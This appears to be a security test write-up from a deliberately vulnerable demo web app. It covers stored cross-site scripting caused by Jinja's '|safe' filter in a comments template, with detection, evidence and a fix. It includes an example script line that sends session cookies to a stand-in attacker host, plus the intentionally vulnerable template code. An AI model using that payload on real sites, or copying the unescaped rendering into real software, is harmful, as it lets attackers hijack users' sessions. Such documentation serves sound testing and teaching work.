# SWA-INPV-02 Stored Cross-Site Scripting in Public Comments

| ID | WSTG v4.2 | OWASP Top 10:2025 | ASVS 5.0 | CWE |
|---|---|---|---|---|
| SWA-INPV-02 | [WSTG-INPV-02](https://wstg.owasp.org/v4.2/4-Web_Application_Security_Testing/07-Input_Validation_Testing/02-Testing_for_Stored_Cross_Site_Scripting) | A05 Injection | V1.2.1, V3.4.3 | CWE-79 |

## Summary

Any logged-in user can post a comment on `/comments`. The template renders the
comment with Jinja's `|safe` filter, which turns autoescaping off, so HTML and
`<script>` in a comment run in the browser of everyone who opens the page.

## Test Objectives

- Find stored user input that is later shown to other users.
- Check whether it is encoded for the HTML context it is written into.
- Show that script runs in another user's session.

## Vulnerable code (before)

[`app/vulnerable/templates/comments.html:14`](../../app/vulnerable/templates/comments.html#L14)

```jinja
<li><strong>{{ c['author'] }}</strong>: <span class="comment-body">{{ c['body']|safe }}</span></li>
```

The app also sends no Content-Security-Policy (see SWA-CONF-02) and the session cookie
is not HttpOnly, so a script can read it: `<script>fetch('//attacker/?c='+document.cookie)</script>`.

## How to Test

**Static.** Search templates for `|safe`, `Markup(`, `{% autoescape false %}`. The
Semgrep registry rules did not flag `|safe` in a `.html` template in our runs; the
custom rule `swa-jinja-safe-filter` in
[`scanners/semgrep/custom-rules.yml`](../../scanners/semgrep/custom-rules.yml) does.

**Dynamic.** Log in as `alice`, post `<b id="x">bold</b><script>alert(1)</script>`,
then open `/comments` as a different user (or anonymously). On app/vulnerable the tag
is part of the page DOM. ZAP's active scan includes the persistent XSS rules
(40014/40016/40017).

**Manual.** Code review checklist item A3 (autoescaping on; no `|safe` on user data).

## Evidence


Final evidence run of 2026-12-10, commit `1328761` (see `evidence/*/RUN_INFO.json` for tool versions). Only tools that reported something for this flaw are listed; the rest reported nothing.

| Tool | Before (app/vulnerable) | After (app/secure) | Raw output |
|---|---|---|---|
| Semgrep | swa-jinja-safe-filter (high), `app/vulnerable/templates/comments.html:14` | nothing reported | [before](../../evidence/before/semgrep/semgrep.sarif), [after](../../evidence/after/semgrep/semgrep.sarif) |
| ZAP full | 40014: Cross Site Scripting (Persistent) (high)<br>40012: Cross Site Scripting (Reflected) (high) | nothing reported | [before](../../evidence/before/zap-full/zap-full.html), [after](../../evidence/after/zap-full/zap-full.html) |
| pytest | 1 failed, 0 passed | 0 failed, 1 passed | [before](../../evidence/before/pytest/pytest.txt), [after](../../evidence/after/pytest/pytest.txt) |

ZAP reported the flaw twice: 40014 (persistent) on `GET /comments` and 40012
(reflected) on the `POST /comments` response, which already contains the stored
comment. Both are this one flaw. The Semgrep registry rules reported nothing; the
`|safe` was found only by the custom rule.

## Remediation

Remove `|safe`; Jinja autoescaping then encodes `< > & " '`. Fix commit
[`ce06d37`](../../../../commit/ce06d37).

[`app/secure/templates/comments.html:15`](../../app/secure/templates/comments.html#L15)

```jinja
<li><strong>{{ c['author'] }}</strong>: <span class="comment-body">{{ c['body'] }}</span></li>
```

Defence in depth (SWA-CONF-02): a CSP with `script-src 'self'` blocks inline scripts,
and the session cookie is HttpOnly.

## Verification

[`tests/security/test_swa_inpv_02_stored_xss.py`](../../tests/security/test_swa_inpv_02_stored_xss.py)
posts a marked `<script>` comment as alice and reads `/comments` anonymously. It fails
on app/vulnerable (the raw tag is in the page) and passes on app/secure (only
`&lt;script&gt;` is present).

## Tools

Semgrep (custom rule), ZAP active scan, pytest.

## References

- OWASP WSTG v4.2, [Testing for Stored Cross Site Scripting](https://wstg.owasp.org/v4.2/4-Web_Application_Security_Testing/07-Input_Validation_Testing/02-Testing_for_Stored_Cross_Site_Scripting)
- [OWASP Top 10:2025 A05 Injection](https://top10.owasp.org/2025/A05_2025-Injection/)
- [OWASP Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [CWE-79](https://cwe.mitre.org/data/definitions/79.html)
